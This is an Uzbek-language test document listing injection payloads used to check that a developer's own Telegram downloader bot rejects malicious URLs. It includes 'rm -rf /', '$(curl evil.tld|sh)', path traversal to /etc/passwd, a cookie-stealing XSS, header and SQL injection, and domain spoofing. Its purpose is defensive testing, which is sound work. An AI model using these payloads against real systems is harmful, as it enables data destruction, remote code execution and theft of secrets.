# In'ektsiya sinov namunalari (o'z botimizni sinash uchun)

> ⚠️ **Faqat o'z botingizga.** Bu payload'larni begona botlarga yuborish —
> ruxsatsiz hujum. Bizning botimiz ularni rad etishini tekshirish uchun.

Sinashning ikki yo'li:

1. **Skript bilan (tavsiya, hozir ishlaydi):**
   ```bash
   PYTHONPATH=. .venv/bin/python scripts/security_probe.py
   ```
   Har payload haqiqiy `parse()` funksiyamizdan o'tadi. Kutilgan natija:
   barchasi `REJECTED` yoki `NEUTRALISED`, bironta ham `LEAKED` emas.

2. **Telegram xabari bilan (bot deploy qilingandan keyin):** quyidagi
   satrlarni botga yuboring. Kutilgan javob: "Bu havolani tanimadim…"
   (`error.unsupported_url`), server hech qanday buyruq bajarmasligi kerak.

---

## 1. Buyruq in'ektsiyasi (command injection)

`$(...)`, backtick, `;`, `|`, `&&` — qobiq metabelgilari. Faqat kod satrni
qobiqqa bersa xavfli; bizda yt-dlp Python API va `subprocess` ro'yxat bilan
ishlaydi, qobiq yo'q.

```
https://www.youtube.com/watch?v=$(rm -rf /)
https://www.youtube.com/watch?v=`rm -rf /`
https://www.youtube.com/watch?v=a;rm -rf /
https://www.youtube.com/watch?v=a && rm -rf /
https://www.youtube.com/watch?v=a|whoami
https://www.youtube.com/watch?v=$(curl evil.tld|sh)
```

## 2. Argument in'ektsiyasi (ffmpeg / yt-dlp bayroqlari)

`-` bilan boshlanadigan qiymat vosita bayrog'i sifatida talqin qilinishi
mumkin. Bizda `media_id` faqat kesh kaliti va havola uchun; vositaga to'liq
URL beriladi.

```
https://www.youtube.com/watch?v=--exec=rm
https://www.youtube.com/watch?v=-o/etc/passwd
https://www.youtube.com/watch?v=--config-location
```

## 3. Yo'ldan chiqish (path traversal)

Fayl nomiga `../` tushib, boshqa faylni yozishga urinish.

```
https://www.youtube.com/watch?v=../../../etc/passwd
https://www.instagram.com/reel/..%2f..%2fetc%2fpasswd/
https://www.youtube.com/watch?v=....//....//etc
```

## 4. Boshqaruv belgilari (null bayt, satr ko'chirish)

Log in'ektsiyasi va HTTP header ajratish uchun ishlatiladi.

```
https://www.youtube.com/watch?v=abc<NULL>evil       (abc\x00evil)
https://www.youtube.com/watch?v=abc<LF>Host: evil   (abc\nHost: ...)
https://www.youtube.com/watch?v=abc<CRLF>Set-Cookie (abc\r\n...)
```

## 5. Sxema in'ektsiyasi (XSS / lokal fayl)

```
javascript:alert(document.cookie)
data:text/html,<script>alert(1)</script>
file:///etc/passwd
file:///proc/self/environ
```

## 6. Host soxtalashtirish (domen aldash)

Havola YouTube'ga o'xshaydi, lekin haqiqiy host boshqa.

```
https://youtube.com.evil.tld/watch?v=abc      (host = evil.tld)
https://youtube.com@evil.tld/watch?v=abc      (host = evil.tld)
https://evil.tld/youtube.com/watch?v=abc      (yo'lda youtube)
https://evil.tld#youtube.com/watch?v=abc      (fragmentda youtube)
```

## 7. Gomograf (lotinga o'xshash kirill harflari)

```
https://youtubе.com/watch?v=abc     (oxirgi 'е' — kirill U+0435)
https://аpple.com/watch?v=abc       (birinchi 'а' — kirill U+0430)
```

## 8. Resurs tugatish (DoS urinishi)

```
https://www.youtube.com/watch?v=aaaa...   (5000 belgi)
https://www.instagram.com/a/a/a/a/...     (2000 chuqurlik)
```

## 9. SQL-ga o'xshash (baza in'ektsiyasi)

```
https://www.youtube.com/watch?v='; DROP TABLE users;--
https://www.youtube.com/watch?v=1' OR '1'='1
```

---

## Bizning himoya qatlamlari

| Qatlam | Nima qiladi |
|---|---|
| `_CONTROL_CHARS` | null bayt, `\n`, `\r` ni tahlilgacha rad etadi |
| `_SAFE_MEDIA_ID` = `^[A-Za-z0-9_-]{1,128}$` | qobiq metabelgilari, bo'shliq, slash, nuqta o'tmaydi |
| Sxema tekshiruvi | faqat `http`/`https` |
| Host tekshiruvi | `urlparse().hostname` — `@`, `#`, yo'ldagi soxta domenni tutmaydi |
| yt-dlp Python API | qobiq yo'q → buyruq in'ektsiyasi imkonsiz |
| ffmpeg `create_subprocess_exec` | argumentlar ro'yxati, qobiq yo'q |
| SQLAlchemy | parametrli so'rovlar → SQL in'ektsiya yo'q |

Oxirgi sinov: **29 payload, 0 sizib chiqish** (`scripts/security_probe.py`).
